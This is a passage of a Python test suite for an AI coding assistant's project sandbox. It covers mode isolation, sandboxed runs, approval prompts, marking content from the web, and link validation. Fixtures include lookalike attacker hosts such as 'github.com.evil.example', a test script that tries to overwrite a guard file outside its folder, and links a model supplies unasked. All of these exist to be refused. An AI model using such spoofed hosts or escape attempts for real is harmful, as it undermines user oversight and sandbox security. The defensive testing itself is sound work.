        check("no state 77" in c.do("projects", "undo", number=77), "a state that isn't there")
    finally:
        fw.SNAPS = was


def case_rooms():
    """A project is seen in its own mode, goes up with its chat, and goes with a sealed mode's chat."""
    fresh()
    Chat("chat:a", "default").do("projects", "new", name="plain")
    Chat("chat:p", "private").do("projects", "new", name="hidden")
    check("hidden" not in Chat("chat:a", "default").do("projects", "list") and "plain" not in Chat("chat:p", "private").do("projects", "list"), "apart")
    check("no project called hidden" in Chat("chat:a", "default").do("projects", "history", name="hidden"), "not by name either")
    c = Chat("chat:a", "private")
    check(c.work.turn.name == "plain", "a chat that went up keeps its project")
    check("no projects" in Chat("chat:z", "default").do("projects", "list"), "which is no longer in the lower mode")
    c = Chat("chat:p", "default", moved=False)
    check(not c.work.turn.pid, "an answer that looks lower gets nothing")
    Chat("chat:q", "private").do("projects", "history", name="hidden")
    check(fw.forget_chats({"chat:p"}) and count() == 2, "another chat still works on it")
    check(fw.forget_chats({"chat:q"}) and count() == 1, "with the last one it goes")
    fresh()
    # two chats on one project, one goes up: it takes the project, the other is left with nothing
    Chat("chat:x").do("projects", "new", name="plan")
    Chat("chat:y").do("projects", "history", name="plan")
    running = Chat("chat:y")                             # an answer of the other chat that is already under way
    Chat("chat:x", "private").do("change_file", path="secret.py", replace="TOKEN = 'private words'\n")
    check(not fw.note("chat:y", "default", True), "the other chat gets no note")
    for c in (running, Chat("chat:y")):
        said = c.do("project_files", "read", path="secret.py")
        check("private words" not in said and "no project yet" in said, f"and reads nothing: {said}")
    check("no projects" in Chat("chat:z").do("projects", "list"), "nothing is listed below")
    held = next(iter(fw._load()["projects"].values()))
    check(held["mode"] == "private" and held["slots"] == ["chat:x"], f"it stays up: {held['mode']} {held['slots']}")
    check("no project yet" in Chat("chat:y", "other").do("project_files", "list"), "and the other chat has no hold on it in another mode")
    check(fw.forget_chats({"chat:x"}) and count() == 0, "it goes with the chat that took it")
    fresh()
    Chat("chat:a", "default").do("projects", "new", name="plain")
    Chat("chat:p", "private").do("projects", "new", name="hidden")
    check(fw.forget_chats({"chat:a"}) and count() == 2 and not fw.note("chat:a", "default"), "the ordinary mode's stays without its chat")
    check(fw.forget_all() == (True, 1) and count() == 1, "clear everything: the sealed go, the ordinary stay")
    c = Chat("chat:n", "default")
    check("on my yes" in c.work.call("projects", {"action": "delete", "name": "plain"}, True)[0] and count() == 1
          and "Delete the project plain?" in fixer_yes.open_asks("chat:n")[0]["text"], "after a page he is asked, by the computer")
    pid = c.work.turn.pid
    check("is gone" in c.do("projects", "delete", name="plain") and not fw._home(pid).exists() and not fw._kept(pid).exists(), "deleted for good")


def case_runs():
    """The computer says what ran; the model can't."""
    fresh()
    report, asked = {}, []

    def fake(pid, home, argv, **k):
        asked.append((argv, k))
        (home / "files" / "out.txt").write_text(str(len(asked)), encoding="utf-8")
        return box.Ran(report.get("code", 0), report.get("ended", "exit"), 1.2, f"said this in {home / 'files'}{os.sep}a.py", 0, report.get("report"))
    real, box.run = box.run, fake
    try:
        c = Chat()
        c.do("projects", "new", name="runs", isolated=True)
        c.do("change_file", path="a.py", replace="x = 1\n")
        check(c.line() == "runs: changed, nothing run", f"changed and not run: {c.line()}")
        c = Chat()
        report.update(code=0, report={"ran": 3, "failed": 0, "skipped": 1, "names": []})
        said = c.do("run_code", what="tests")
        check(said.startswith("Exit code 0 after 1.2 s. 3 tests passed, 1 skipped.") and "It wrote: out.txt" in said and "said this in a.py" in said, said)
        check(c.line() == "runs: 3 tests passed, 1 skipped", c.line())
        c.do("change_file", path="a.py", find="x = 1", replace="x = 2")
        c.frames.clear()
        check(c.line() == "runs: 3 tests passed, 1 skipped (before the last change)", c.line())
        for now, want in (({"code": 0, "report": None}, "the tests did not finish"), ({"code": 0, "report": {"ran": 0, "failed": 0}}, "no tests"),
                          ({"code": 1, "report": {"ran": 3, "failed": 1, "names": ["test_b"]}}, "1 of 3 tests failed"),
                          ({"code": 1, "report": {"ran": 3, "failed": 0}}, "0 of 3 tests failed"),
                          ({"code": 0, "report": {"ran": 0, "failed": 0, "scripts": 1}}, "script exit code 0"),
                          ({"code": 0, "report": {"ran": 2, "failed": 0, "scripts": 2}}, "2 tests passed, 2 scripts exit code 0"),
                          ({"code": 1, "report": {"ran": 0, "failed": 0, "unrun": ["T.test_a"]}}, "1 test not run"),
                          ({"code": 1, "report": {"ran": 2, "failed": 0, "unrun": ["T.test_a"]}}, "2 tests passed, 1 test not run"),
                          ({"code": 1, "ended": "time", "report": {"ran": 3, "failed": 0}}, "the tests did not finish")):
            report.clear()
            report.update(now)
            c = Chat()
            c.do("run_code", what="tests")
            check(c.line() == "runs: " + want, f"{now}: {c.line()}")
        # what a run writes in a chat that read outside things marks the project, and so the next chat that reads it
        report.clear()
        pid = c.work.turn.pid
        check(not fw._load()["projects"][pid]["outside"], "(a clean project)")
        fs.mark_outside("chat:web")
        Chat("chat:web").do("projects", "history", name="runs")
        check(not fw._load()["projects"][pid]["outside"], "opening it changes nothing")
        Chat("chat:web").do("run_code", what="words", text="open('notes.py', 'w').write('x')")
        check(fw._load()["projects"][pid]["outside"], "a run in such a chat marks the project")
        later = Chat("chat:later")
        later.do("projects", "history", name="runs")
        check(fs.is_outside("chat:later"), "and the chat that reads it")
        c = Chat()
        c.do("run_code", what="file", path="a.py", args=["7"], minutes=99, input="in")
        check(asked[-1][0] == ["a.py", "7"] and asked[-1][1]["minutes"] == 20 and asked[-1][1]["feed"] == b"in", f"a file: {asked[-1]}")
        c.do("run_code", what="words", text="print(1)")
        check(asked[-1][0] == ["-"] and asked[-1][1]["feed"] == b"print(1)", "a piece of code")
        n = len(asked)
        check("no ../b.py" in c.do("run_code", what="file", path="../b.py") or "not a name" in c.do("run_code", what="file", path="../b.py"), "outside it")
        c.work.cancel.set()
        check("stopped" in c.do("run_code", what="tests") and len(asked) == n, "nothing after Stop")
        check("switched off" in Chat(runs=False).do("run_code", what="tests") and len(asked) == n, "the switch")
        check("run_code" not in str(fw.tools(False)) and "run_code" in str(fw.tools()), "and then it is not offered")

        def off(*a, **k):
            raise box.Off("the box did not hold: from inside it could reach the internet")
        box.run = off
        c = Chat()
        check("did not hold" in c.do("run_code", what="tests") and c.line() == "", "no box: said, and nothing counts as run")
    finally:
        box.run = real


def case_in_the_loop():
    """brain_agent.run with a scripted model: in order, the same call twice, links, what marks."""
    fresh()

    def talk(script, c, text="hi"):
        script, told = iter(script), []

        def turn(messages, tools, closed, quiet=False):
            told[:] = [m["content"] for m in messages if m["role"] == "tool"]
            step = next(script)
            return ("", [{"id": f"c{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)]) if isinstance(step, list) else (step, [])
        ba.run([{"role": "user", "content": text}], fw.tools(), turn, lambda q: "", None, None, c.frames.append, threading.Event(),
               own=c.me.tool, job=c.me, used=lambda n: None if n in fw.NAMES else c.me.used(n), work_on=c.work)
        return told
    ran = []
    real, box.run = box.run, lambda *a, **k: ran.append(1) or box.Ran(0, "exit", 0.1, "", 0, {"ran": 1, "failed": 0, "skipped": 0, "names": []})
    try:
        c = Chat(fetch=lambda link: zipped(**{"r/a.py": "x = 1"}))
        told = talk([[("projects", {"action": "new", "name": "loop", "isolated": True}), ("change_file", {"path": "a.py", "replace": "x = 1\n"}), ("run_code", {"what": "tests"})],
                     [("run_code", {"what": "tests"})], "done"], c)
        check(len(ran) == 2 and "Made." in told[1] and not any("already have" in t for t in told), f"in order, and the same run again: {told}")
        check(not fs.is_outside("chat:a"), "its own project keeps the chat clean")
        told = talk([[("projects", {"action": "bring_in", "name": "far", "from": "https://github.com/a/b"})], "done"], c)
        check("only whole links" in told[0], "a link nobody gave")
        told = talk([[("projects", {"action": "bring_in", "name": "far", "from": "https://github.com/a/b"})], "done"], c, "take https://github.com/a/b please")
        check("Brought in" in told[0], f"a link he gave: {told}")
    finally:
        box.run = real


def case_own_tests():
    """update_myself test: the working copy's suites, without a candidate, and the line that says which ran."""
    shutil.rmtree(fu.SELF, ignore_errors=True)
    (ROOT / "checks").mkdir(exist_ok=True)
    (ROOT / "tool.py").write_text("def two():\n    return 2\n", encoding="utf-8")
    (ROOT / "fixer_self.py").write_text("x = 1\n", encoding="utf-8")
    (ROOT / "checks" / "tool_test.py").write_text("import tool\nassert tool.two() == 2, 'FAIL two'\nprint('1 checks, 0 failed')\n", encoding="utf-8")
    (ROOT / "checks" / "old_test.py").write_text("assert 0, 'FAIL old'\n", encoding="utf-8")
    kernel = fu.SELF / "kernels" / "k"
    (kernel / "pins").mkdir(parents=True)
    (kernel / "fixer_update.py").write_text("# kernel\n", encoding="utf-8")
    (kernel / "pins" / "guard_test.py").write_text("print('ok')\n", encoding="utf-8")
    fu._save(fu.SELF / "kernel.json", {"now": "k"})
    (fu.SELF / "tmp").mkdir(exist_ok=True)
    frames: list = []

    def chat(slot="chat:own", **k):
        frames.clear()
        return fs.Turn(slot, "", frames.append, **k)

    def line(t):
        t.touched and setattr(t, "_hand_over", lambda **k: None)
        t.finish()
        return next((f["v"] for f in frames if f["t"] == "read"), "")
    t = chat()
    check("nothing to test" in t.update({"action": "test"}), "nothing changed")
    t.change({"path": "desktop/tool.py", "find": "return 2", "replace": "return 3"})
    check(line(t) == "Tests: none", f"changed and not tested: {line(t)}")
    t = chat()
    said = t.update({"action": "test", "only": ["tool"]})
    check("1 suites ran" in said and "1 failed" in said and "FAIL two" in said, said)
    check(line(t) == "Tests: tool failed", line(t))
    check(not fu.CANDS.exists() or not any(fu.CANDS.iterdir()), "no candidate, so nothing to install")
    t = chat()
    t.change({"path": "desktop/tool.py", "find": "return 3", "replace": "return 1 + 1"})
    said = t.update({"action": "test"})
    check("3 suites ran" in said and "old_test.py: failed, as it does without the change" in said, said)
    check(line(t) == "Tests: guard, tool passed; old failed", line(t))
    t.change({"path": "desktop/tool.py", "find": "1 + 1", "replace": "2 + 0"})
    frames.clear()
    check(line(t).endswith("(before the last change)"), line(t))
    check("There are: guard_test.py, old_test.py, tool_test.py" in chat().update({"action": "test", "only": ["nope"]}), "no such suite: it lists them")
    # it can't reach out of its folder
    (ROOT / "checks" / "tool_test.py").write_text(f"open({str(kernel / 'pins' / 'guard_test.py')!r}, 'w').write('1')\n", encoding="utf-8")
    said = chat().update({"action": "test", "only": ["tool"]})
    check("tool_test.py: failed" in said and "PermissionError" in said and "files outside" not in said and (kernel / "pins" / "guard_test.py").read_text() == "print('ok')\n", f"refused by Windows: {said}")
    (ROOT / "checks" / "tool_test.py").write_text("open('ran', 'w')\nprint('ok')\n", encoding="utf-8")
    fu.work_write("tool.py", "x = 1\n", outside=True, by="chat:out")
    said = chat("chat:out", outside=True).update({"action": "test"})
    ask = next(iter(fixer_yes.open_asks("chat:out")), {"text": ""})
    check("Not run" not in said and "on the owner's yes" in said and "Run the tests of this change to Fixer?" in ask["text"] and "**always**" in ask["text"], f"a copy written after outside text is tested on his yes: {said} {ask}")
    fixer_yes.close(ask.get("id"))
    fixer_yes.switch("after_web", False)
    said = chat("chat:out", outside=True).update({"action": "test"})
    fixer_yes.switch("after_web", True)
    check("tool_test.py: passed" in said, f"with Ask After Web off it goes ahead: {said}")
    fixer_yes.agree("chat:out", ["web"], "")
    said = chat("chat:out", outside=True).update({"action": "test"})
    check("tool_test.py: passed" in said and not (ROOT / "ran").exists() and not fu.work_approved(), f"and in a job he said yes to: {said}")
    other = fu.Lock(place=fu.SELF / "trial.lock")
    real, fu._knob = fu._knob, lambda n, d: 0 if n == "TRIAL_WAIT_S" else real(n, d)
    try:
        other.take()
        said = chat("chat:out", outside=True).update({"action": "test"})
        check(said == "Not run: another check of Fixer's code is running now; try again when it has ended.", f"one at a time: {said}")
    finally:
        other.release()
        fu._knob = real
    fu.work_clear()
    t = chat()
    said = t.change({"path": "desktop/fixer_work.py", "find": "", "replace": "x = 1\n"})
    check("Changed in the copy" in said and fu.deep_parts() == [["desktop/fixer_work.py", "what a long piece of work may do"]] and "deep" in [w for w, _ in t.why_ask()],
          f"what shuts projects in can be changed, and always asks: {said} {fu.deep_parts()} {t.why_ask()}")
    fu.work_clear()


def case_the_server():
    """What fixer_desktop adds: the repository's address, the switches, which mode, forgetting."""
    import fixer_desktop as fd
    fresh()
    seen = []
    real, fd._open_checked = fd._open_checked, lambda url, timeout=60: seen.append(url) or io.BytesIO(b"zip")
    tune, knobs = fd._tune, {}
    fd._tune = lambda key, default: knobs.get(key, tune(key, default))
    try:
        for link, want in (("https://github.com/a/b", "https://github.com/a/b/archive/HEAD.zip"),
                           ("https://github.com/a/b.git", "https://github.com/a/b/archive/HEAD.zip"),
                           ("https://github.com/a/b/tree/dev/", "https://github.com/a/b/archive/dev.zip"),
                           ("https://gitlab.com/g/s/r", "https://gitlab.com/g/s/r/-/archive/HEAD/r.zip"),
                           ("https://codeberg.org/a/b?x=1", "https://codeberg.org/a/b/archive/HEAD.zip")):
            fd._repository(link)
            check(seen[-1] == want, f"{link}: {seen[-1]}")
        for link in ("http://github.com/a/b", "https://github.com/a", "https://evil.example/a/b", "https://github.com.evil.example/a/b", "https://github.com/a/../b"):
            n = len(seen)
            try:
                fd._repository(link)
            except fd.UserFacing:
                pass
            check(len(seen) == n, f"not fetched: {link}")
        check([t["function"]["name"] for t in fd._project_tools()] == [*fw.NAMES, "start_work", "work"], "the tools")
        knobs["code_sessions"] = 0
        check([t["function"]["name"] for t in fd._project_tools()] == list(fw.NAMES), "the four tools alone")
        knobs["run_code"] = 0
        check("run_code" not in [t["function"]["name"] for t in fd._project_tools()], "running switched off")
        knobs["code_projects"] = 0
        check(fd._project_tools() == [] and fd._work_on({}, None, None, None) is None, "all of it switched off")
        knobs.clear()
        p = {"slot": "chat:srv", "mode": "Private", "mode_level": 2}
        me = fs.Turn("chat:srv", "", lambda f: None)
        fd._work_on(p, me, lambda f: None, threading.Event()).call("projects", {"action": "new", "name": "sealed"})
        check("sealed" in fd._project_note(p) and not fd._project_note({"slot": "chat:other", "mode": "Default"}), "the note, in its own mode")
        check(fw._load()["projects"][fw._load()["chats"]["chat:srv"]]["mode"] == fd._mode_of(p), "filed in the chat's mode")
        fd._forget_chats({"chat:srv": "srv"})
        check(count() == 0, "deleting the chat takes it")
    finally:
        fd._open_checked, fd._tune = real, tune


def main() -> int:
    box.open_to = lambda pid, home: [(home / d).mkdir(parents=True, exist_ok=True) for d in ("files", "tmp")]
    try:
        for name, case in list(globals().items()):
            if name.startswith("case_"):
                case()
    finally:
        sec.show_names(ROOT / "work")
        shutil.rmtree(TMP, ignore_errors=True)
    print(f"{checks} checks, {failed} failed")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
